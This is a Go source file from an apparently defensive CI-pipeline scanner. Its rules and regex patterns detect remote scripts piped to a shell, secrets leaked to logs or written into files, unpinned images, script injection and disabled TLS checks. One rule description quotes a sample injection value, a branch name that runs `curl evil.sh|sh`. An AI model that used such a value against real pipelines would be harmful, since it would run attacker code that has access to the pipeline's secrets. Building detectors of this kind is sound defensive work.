// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package scan

import (
	"regexp"
	"slices"
	"strings"

	"go.yaml.in/yaml/v3"

	"github.com/codefreex/kestiro/pkg/core"
)

// The checks in this file look at one pipeline script line at a time. They
// are the same for every CI service; only the way a service names its
// variables differs.

// ciService is what the shared checks need to know about a CI service.
type ciService struct {
	remote, printed, secret, image, inject, tls *Rule
	// outsider matches text in a script that people outside the project
	// choose and that the service pastes in before the shell reads it.
	outsider *regexp.Regexp
	// eval matches a shell that is told to run outsider text again.
	eval *regexp.Regexp
	// secretRef matches a secret inside a script. A name in group 1 is that
	// of a variable, which is a secret only if it is named like one.
	secretRef *regexp.Regexp
}

func ciServiceRules(id, name, file string, fx [6][2]string) ciService {
	mk := func(i int, slug, cwe string, sev core.Severity, precise bool, title, desc, fix, cvss string) *Rule {
		if fx[i][0] == "" {
			return nil
		}
		r := ciRule("ci."+id+"-"+slug, cwe, sev, precise, title, desc, fix, cvss, file, fx[i][0], fx[i][1])
		register(r)
		return r
	}
	return ciService{
		remote: mk(0, "remote-script", "CWE-494", core.SevMedium, false,
			name+" pipeline downloads and runs a script",
			"A step pipes a downloaded script into a shell. If the download is tampered with, the runner executes the attacker's code with the pipeline's credentials.",
			"Download to a file, verify its checksum or signature, then run it; or use a pinned image that already contains the tool.", cvssSupplyChain),
		printed: mk(1, "secret-printed", "CWE-532", core.SevMedium, false,
			name+" pipeline prints a secret to its log",
			"A step writes a secret to the job log. The service hides the exact value, but not a changed form of it (encoded, reversed or split over lines), and logs are readable by many more people than the secret itself.",
			"Remove the line. To check that a secret is set, print only whether it is empty. If the log was public, change the secret.", cvssInfoLeak),
		secret: mk(2, "secret-in-file", "CWE-798", core.SevHigh, true,
			"Secret written into the "+name+" pipeline file",
			"A password, token or key has its value in the pipeline file, which everyone with read access to the repository can see.",
			"Store the value in the CI service's secret store and refer to it by name, then change the secret that was exposed.", cvssSecret),
		image: mk(3, "image-unpinned", "CWE-829", core.SevLow, true,
			name+" job image not pinned",
			"The job image has no tag or uses 'latest', so the pipeline can run a different image on every run.",
			"Pin the image to a version, ideally by digest.", cvssSupplyChain),
		inject: mk(4, "script-injection", "CWE-94", core.SevHigh, true,
			name+" pipeline runs text controlled by outsiders as a script",
			"The service pastes a branch name, pull request title or commit message into the script before the shell reads it. A crafted name such as `x\";curl evil.sh|sh;\"` runs as a command with the pipeline's secrets.",
			"Hand the value to the script as an environment variable and use it in double quotes, so the shell treats it as text.", cvssNetCritical),
		tls: mk(5, "tls-check-disabled", "CWE-295", core.SevMedium, true,
			name+" pipeline turns off certificate checks",
			"A step downloads or uploads with certificate checking switched off. Anyone on the network path can change what the pipeline installs or read what it sends.",
			"Remove the option. If the server uses a private certificate, install that certificate on the runner.", cvssNetMedium),
	}
}

var (
	// installHosts serve the official installers of widely used tools.
	installHosts = regexp.MustCompile(`https://(?:sh\.rustup\.rs|get\.docker\.com|deno\.land|bun\.sh|get\.pnpm\.io|get\.sdkman\.io|get\.helm\.sh|astral\.sh|install\.python-poetry\.org|dl\.google\.com|sdk\.cloud\.google\.com|packages\.microsoft\.com|aka\.ms|deb\.nodesource\.com|rpm\.nodesource\.com|cli\.codecov\.io|uploader\.codecov\.io|codecov\.io|apt\.llvm\.org|cli\.github\.com|get\.k3s\.io|raw\.githubusercontent\.com/(?:helm/helm|Homebrew/install|nvm-sh/nvm|golangci/golangci-lint|rust-lang|docker/docker-install)/)`)
	printRe      = regexp.MustCompile(`(?i)(?:^|[;&|(]\s*|\bthen\s+|\bdo\s+)(?:@?echo|printf|print|Write-Host|Write-Output|console\.log\()`)
	encodeRe     = regexp.MustCompile(`(?i)\|\s*(?:base64|base32|xxd|od|hexdump|rev|tac|fold|openssl\s+(?:enc|base64)|sed\b[^|]*|tr\b[^|]*|cut\b[^|]*)\s*(?:-[\w ]+)?\s*(?:$|;|&&)`)
	tlsOffRe     = regexp.MustCompile(`(?i)(?:\bcurl\b[^\n|;&]*\s(?:-[a-zA-Z]*k[a-zA-Z]*|--insecure)(?:\s|$)|\bwget\b[^\n|;&]*--no-check-certificate|strict-ssl[ =]+false|GIT_SSL_NO_VERIFY[=: ]+["']?(?:1|true)|http\.sslVerify[ =]+["']?false|NODE_TLS_REJECT_UNAUTHORIZED[=: ]+["']?0|PYTHONHTTPSVERIFY[=: ]+["']?0|--trusted-host[ =]|-SkipCertificateCheck)`)
	localURLRe   = regexp.MustCompile(`(?i)https?://(?:localhost|127\.|\[::1\]|0\.0\.0\.0|host\.docker\.internal|[a-z0-9-]+(?::\d+|/|\s|$|"|'))`)
	secretEnvRe  = regexp.MustCompile(`(?i)(?:PASSWORD|PASSWD|SECRET|TOKEN|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY|CREDENTIALS?)$`)
)

// lineHits checks a script. at is the line the script begins on.
func (c ciService) lineHits(rel string, lines []string, script string, at int) []Hit {
	var hits []Hit
	add := func(r *Rule, line string, sev core.Severity) {
		if r == nil {
			return
		}
		n := at
		if t := strings.TrimSpace(line); t != "" {
			if f := lineFrom(lines, at, t); strings.Contains(lineAt(lines, f), t) {
				n = f
			}
		}
		hits = append(hits, Hit{Rule: r, File: rel, Line: n, Snippet: lineAt(lines, n), Severity: sev})
	}
	for _, l := range strings.Split(joinContinued(script), "\n") {
		t := strings.TrimSpace(l)
		if t == "" || strings.HasPrefix(t, "#") {
			continue
		}
		first := strings.SplitN(l, "\x00", 2)[0]
		l = strings.ReplaceAll(l, "\x00", " ")
		if curlPipeRe.MatchString(l) && !installHosts.MatchString(l) {
			add(c.remote, first, "")
		}
		if tlsOffRe.MatchString(l) && !localURLRe.MatchString(l) {
			add(c.tls, first, "")
		}
		if c.outsider != nil && c.outsider.MatchString(l) {
			add(c.inject, first, "")
		}
		if c.eval != nil && c.eval.MatchString(l) {
			add(c.inject, first, core.SevMedium)
		}
		if sev, ok := c.prints(l); ok {
			add(c.printed, first, sev)
		}
	}
	return hits
}

// prints says whether a line writes a secret to the log.
func (c ciService) prints(l string) (core.Severity, bool) {
	if c.secretRef == nil || strings.Contains(l, "add-mask") || strings.Contains(l, "issecret=true") {
		return "", false
	}
	p := printRe.FindStringIndex(l)
	if p == nil || strings.Contains(l[p[0]:p[1]], "(") && !strings.Contains(l[p[0]:p[1]], "log(") {
		return "", false // $(echo ...) is kept in a variable
	}
	rest := l[p[1]:]
	for _, m := range c.secretRef.FindAllStringSubmatchIndex(rest, -1) {
		if len(m) > 3 && m[2] >= 0 && !secretEnvRe.MatchString(rest[m[2]:m[3]]) {
			continue
		}
		if m[0] > 0 && rest[m[0]-1] == '\\' {
			continue // printed as text
		}
		if strings.Count(rest[:m[0]], "'")%2 == 1 && !strings.Contains(rest[m[0]:m[1]], "{{") {
			continue // the shell does not fill it in
		}
		end := rest[m[1]:]
		if i := strings.IndexAny(end, "|><"); i >= 0 {
			if end[i] == '|' && encodeRe.MatchString(end[i:]) && !strings.Contains(end, ">") {
				return core.SevHigh, true
			}
			return "", false // goes to a file or another program
		}
		if j := strings.Index(rest[:m[0]], "$("); j >= 0 && !strings.Contains(rest[j:m[0]], ")") {
			return "", false // an argument of another command
		}
		return "", true
	}
	return "", false
}

// joinContinued joins lines that end in a backslash. A NUL marks each join,
// so the first line can still be found in the file.
func joinContinued(s string) string {
	return strings.ReplaceAll(strings.ReplaceAll(s, "\r\n", "\n"), "\\\n", "\x00")
}

func lineAt(lines []string, n int) string {
	if n >= 1 && n <= len(lines) {
		return lines[n-1]
	}
	return ""
}

// ciImageHit reports a job image without a fixed version.
func ciImageHit(r *Rule, rel string, lines []string, img string, line int) []Hit {
	if r == nil || img == "" || strings.ContainsAny(img, "$<{ ") || strings.Contains(img, "@sha256:") {
		return nil
	}
	nameTag := img[strings.LastIndex(img, "/")+1:]
	if strings.Contains(nameTag, ":") && !strings.HasSuffix(nameTag, ":latest") {
		return nil
	}
	return []Hit{{Rule: r, File: rel, Line: line, Snippet: lineAt(lines, line)}}
}

// ciSecretHits reports literal secrets among name: value pairs.
var testDatabasePassword = regexp.MustCompile(`(?i)^(?:POSTGRES|PG|MYSQL|MARIADB|SA|MSSQL|DB|DATABASE|REDIS|MONGO|RABBITMQ|ORACLE|CLICKHOUSE)\w*(?:PASSWORD|PASS|PWD|PW)$|^SA_PASSWORD$|^PGPASSWORD$`)

func ciSecretHits(r *Rule, rel string, lines []string, vars *yaml.Node) []Hit {
	if vars == nil || r == nil {
		return nil
	}
	var hits []Hit
	services := slices.ContainsFunc(lines, func(l string) bool { return strings.TrimSpace(l) == "services:" })
	one := func(name, val string, line int) {
		if literalSecret(name, val) && !looksLikeCode(val) && !strings.Contains(val, "<<") {
			h := Hit{Rule: r, File: rel, Line: line, Snippet: maskValue(lineAt(lines, line), val)}
			if services && testDatabasePassword.MatchString(name) {
				h.Severity, h.Label = core.SevLow, core.LabelLead
				h.Description = "A password for a database is written into the pipeline file. The pipeline starts a database of its own for the tests, so this is probably its password and of no use to anybody else. Check that no other database has the same one."
			}
			hits = append(hits, h)
		}
	}
	switch vars.Kind {
	case yaml.MappingNode:
		for i := 0; i+1 < len(vars.Content); i += 2 {
			if v := vars.Content[i+1]; v.Kind == yaml.ScalarNode {
				one(vars.Content[i].Value, v.Value, vars.Content[i].Line)
			}
		}
	case yaml.SequenceNode: // Azure: - name: X, value: Y
		for _, it := range vars.Content {
			if n, v := yget(it, "name"), yget(it, "value"); n != nil && v != nil {
				one(n.Value, v.Value, v.Line)
			}
		}
	}
	return hits
}

// ywalk calls f for every key of every mapping in the document.
func ywalk(n *yaml.Node, f func(key string, val, in *yaml.Node)) {
	if n == nil {
		return
	}
	if n.Kind == yaml.MappingNode {
		for i := 0; i+1 < len(n.Content); i += 2 {
			f(n.Content[i].Value, n.Content[i+1], n)
			ywalk(n.Content[i+1], f)
		}
		return
	}
	for _, c := range n.Content {
		ywalk(c, f)
	}
}
